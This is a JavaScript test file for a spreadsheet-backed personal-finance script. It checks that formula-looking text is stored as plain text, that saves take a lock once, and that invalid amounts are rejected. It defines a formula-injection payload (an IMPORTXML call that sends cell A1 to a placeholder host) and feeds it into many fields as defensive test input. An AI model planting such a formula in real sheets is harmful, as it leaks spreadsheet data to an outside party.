// Run from the PT13 root: node staging/script-safety.test.mjs [other apps-script.gs] [previous apps-script.gs]
// Text stays text, every save takes the lock once, and an invalid number is refused. Simulated Google Sheet, invented amounts.
import assert from 'node:assert/strict'
import {backend,demoSheet,FORMULA} from './fake-google.mjs'

let count=0
const test=(name,run)=>{run();count++;console.log('ok',name)}
const start=()=>{
  const b=backend(process.argv[2]||'apps-script.gs',demoSheet())
  b.ok=(action,body)=>{const r=b.call(action,body);assert(r.ok,`${action}: ${r.error}`);assert(!b.lock.held,'lock released');return r}
  b.no=(action,body,message)=>{const grids=()=>JSON.stringify(Object.values(b.sheets).map(s=>s.grid)),before=grids(),r=b.call(action,body);assert(!r.ok,`${action} should be refused`);assert.match(r.error,message);assert.equal(grids(),before,'nothing written');assert(!b.lock.held)}
  b.formulas=()=>Object.values(b.sheets).flatMap(s=>s.grid.flat()).filter(x=>String(x).startsWith(FORMULA))
  b.ok('getAll');return b
}
const EVIL='=IMPORTXML("https://example.invalid/?x="&A1,"//a")'
const buy=extra=>({transaction_type:'expense',transaction_date:'2027-05-12',amount:10,account_id:'bank',category_id:'food',...extra})
const balance=extra=>({reporting_month:'2027-05',account_id:'bank',actual_balance:100,balance_observed_date:'2027-06-01',...extra})
const value=extra=>({reporting_month:'2027-05',instrument_id:'luna',value_type:'market_value',amount:100,...extra})

test('text that looks like a formula is stored as text, exactly as written',()=>{
  const b=start()
  for(const note of [EVIL,'+62 812 top-up','-5 discount','@shop',' =1+1','\t=1+1','Lunch = fun',"it's fine"]){
    const t=b.ok('addTransaction',{transaction:buy({note})}).transaction
    const row=b.rows('Workbook').find(r=>r.transaction_id===t.transaction_id);assert.equal(row.note,note.trim());assert.equal(t.note,note.trim())
  }
  assert.deepEqual(b.formulas(),[])
})
test('a formula in a date does not reach the month or any other cell',()=>{
  const b=start();for(const transaction_date of ['=A1+B1','=A1+B1x','+A1','2027-05-12=A1'])b.call('addTransaction',{transaction:buy({transaction_date})})
  for(const reporting_month of ['=A1+B1','+A1']){b.call('saveAccountBalance',{balance:balance({reporting_month})});b.call('saveValuation',{valuation:value({reporting_month})});b.call('saveCardBase',{item:{account_id:'cc_one',kind:'subscription',display_name:'Demo',amount:1,start_month:reporting_month,end_month:reporting_month,category_id:'fun'}})}
  assert.deepEqual(b.formulas(),[])
})
test('it stays the same after an edit, and after a repayment rewrites the row',()=>{
  const b=start(),id=b.ok('addTransaction',{transaction:buy({note:EVIL,transaction_type:'split_bill',my_share:4})}).transaction.transaction_id,note=()=>b.rows('Workbook')[0].note
  for(let i=0;i<2;i++){const t=b.ok('getAll').transactions[0];b.ok('updateTransaction',{transaction_id:id,transaction:t});assert.equal(note(),EVIL)}
  b.ok('recordReimbursement',{transaction_id:id,reimbursement:{reimbursement_date:'2027-05-20'}});assert.equal(note(),EVIL);assert.deepEqual(b.formulas(),[])
})
test('every other place that takes text',()=>{
  const b=start()
  b.ok('addTransaction',{transaction:buy({transaction_id:'=A1',source:EVIL,legacy_type:EVIL,migration_notes:EVIL})})
  const r=b.ok('createReceivable',{receivable:{short_reference:EVIL,original_amount:50,source_account_id:'bank',origination_date:'2027-05-01',notes:EVIL}}).result.receivable
  b.ok('updateReceivableMetadata',{receivable_id:r.receivable_id,updates:{notes:EVIL,short_reference:EVIL}})
  b.ok('recordReceivableSettlement',{settlement:{receivable_id:r.receivable_id,amount:20,account_id:'bank',transaction_date:'2027-05-02',note:EVIL}})
  b.ok('saveAccountBalance',{balance:balance({notes:EVIL,source:EVIL})});b.ok('saveValuation',{valuation:value({notes:EVIL,source:EVIL})})
  b.ok('saveMonthSnapshot',{reporting_month:'2027-05',status:'confirmed_closed',rows:[{instrument_id:'luna',amount:1,notes:EVIL,source_reference:EVIL}]})
  b.ok('saveCardBill',{bill:{account_id:'cc_one',kind:'opening',bill_date:'2027-05-10',due_date:'2027-05-28',total_amount:5,minimum_due:1,notes:EVIL}})
  b.ok('saveCardBase',{item:{account_id:'cc_one',kind:'subscription',display_name:EVIL,amount:1,start_month:'2027-01',category_id:'fun',notes:EVIL}})
  assert.deepEqual(b.formulas(),[]);assert.equal(b.ok('getAll').cardBase[0].display_name,EVIL);assert.equal(b.ok('getAll').cardBase[0].start_month,'2027-01')
})
test('each save takes the lock exactly once',()=>{
  const b=start(),once=(action,body)=>{const n=b.lock.taken,r=b.ok(action,body);assert.equal(b.lock.taken,n+1,action);assert.equal(b.lock.flushed,b.lock.taken,action);return r}
  once('saveAccountBalance',{balance:balance()});once('saveValuation',{valuation:value()});once('confirmValuation',{valuation:value()})
  once('saveMonthSnapshot',{reporting_month:'2027-05',status:'confirmed_closed',rows:[{instrument_id:'luna',amount:1}]})
  const id=once('createReceivable',{receivable:{short_reference:'Demo',original_amount:50,source_account_id:'bank',origination_date:'2027-05-01'}}).result.receivable.receivable_id
  once('updateReceivableMetadata',{receivable_id:id,updates:{notes:'x'}});once('recordReceivableSettlement',{settlement:{receivable_id:id,amount:20,account_id:'bank',transaction_date:'2027-05-02'}})
  assert.equal(b.rows('Receivables')[0].status,'Partially Paid')
  const t=once('addTransaction',{transaction:buy()}).transaction;once('updateTransaction',{transaction_id:t.transaction_id,transaction:t});once('deleteTransaction',{transaction_id:t.transaction_id})
  const split=once('addTransaction',{transaction:buy({transaction_type:'split_bill',my_share:4})}).transaction;once('recordReimbursement',{transaction_id:split.transaction_id,reimbursement:{reimbursement_date:'2027-05-20'}})
  once('saveCardBill',{bill:{account_id:'cc_one',kind:'opening',bill_date:'2027-05-10',due_date:'2027-05-28',total_amount:5,minimum_due:1}});once('saveCardLimit',{amount:100})
  const item=once('saveCardBase',{item:{account_id:'cc_one',kind:'subscription',display_name:'Demo',amount:1,start_month:'2027-01',category_id:'fun'}}).item;once('deactivateCardBase',{base_item_id:item.base_item_id})
})
test('a balance or value that is not a number is refused, and nothing is written',()=>{
  const b=start();b.ok('saveAccountBalance',{balance:balance()});b.ok('saveValuation',{valuation:value()})
  for(const bad of ['','abc','5.000.000','Rp 5',null,undefined,'NaN','Infinity']){b.no('saveAccountBalance',{balance:balance({actual_balance:bad})},/number/);b.no('saveValuation',{valuation:value({amount:bad})},/number/);b.no('confirmValuation',{valuation:value({amount:bad})},/number/)}
  b.no('saveValuation',{valuation:value({amount:-1})},/negative/)
  assert.equal(b.rows('AccountBalances')[0].actual_balance,100);assert.equal(b.rows('Asset_Valuations')[0].amount,100)
})
test('zero, an overdraft and thousands commas are still accepted',()=>{
  const b=start();for(const [sent,saved] of [[0,0],['0',0],['-250',-250],['1,200',1200]]){b.ok('saveAccountBalance',{balance:balance({actual_balance:sent})});assert.equal(b.rows('AccountBalances')[0].actual_balance,saved)}
  b.ok('saveValuation',{valuation:value({amount:'0'})});assert.equal(b.rows('Asset_Valuations')[0].amount,0)
})
test('a snapshot with one invalid amount leaves the saved month as it was',()=>{
  const b=start(),save=rows=>({reporting_month:'2027-05',status:'confirmed_closed',rows});b.ok('saveMonthSnapshot',save([{instrument_id:'luna',amount:7},{instrument_id:'orbit',amount:0}]))
  for(const bad of ['',null,'abc'])b.no('saveMonthSnapshot',save([{instrument_id:'luna',amount:8},{instrument_id:'orbit',amount:bad}]),/no valid amount for orbit/)
  assert.deepEqual(b.rows('Portfolio_Snapshots').map(r=>r.amount),[7,0]);b.ok('saveMonthSnapshot',save([{instrument_id:'luna',amount:9}]));assert.deepEqual(b.rows('Portfolio_Snapshots').map(r=>r.amount),[9])
})
if(process.argv[3])test('the previous script reads what this one wrote, writes to it, and this one reads that again',()=>{
  const b=start();b.ok('addTransaction',{transaction:buy({note:EVIL})});b.ok('addTransaction',{transaction:buy({note:'Lunch'})});b.ok('saveAccountBalance',{balance:balance({notes:'+1'})});b.ok('saveValuation',{valuation:value()});b.ok('saveMonthSnapshot',{reporting_month:'2027-04',status:'confirmed_closed',rows:[{instrument_id:'luna',amount:7}]})
  const grids=x=>Object.fromEntries(Object.entries(x.sheets).map(([k,s])=>[k,s.grid])),all=x=>{const r=x.call('getAll');assert(r.ok,r.error);const {lastSync,version,...rest}=JSON.parse(JSON.stringify(r));return rest}
  const saved=all(b),old=backend(process.argv[3],grids(b));assert.deepEqual(all(old),saved);assert.deepEqual(Object.keys(grids(old)),Object.keys(grids(b)))
  const t=saved.transactions.find(x=>x.note==='Lunch'),r=old.call('updateTransaction',{transaction_id:t.transaction_id,transaction:{...t,amount:12}});assert(r.ok,r.error);assert(old.call('saveAccountBalance',{balance:balance({actual_balance:90})}).ok)
  const again=all(backend(process.argv[2],grids(old)));assert.equal(again.transactions.find(x=>x.note==='Lunch').amount,12);assert.equal(again.transactions.find(x=>x.note!=='Lunch').note,EVIL);assert.equal(again.accountBalances[0].actual_balance,90)
})
console.log(`${count} safety tests passed`)
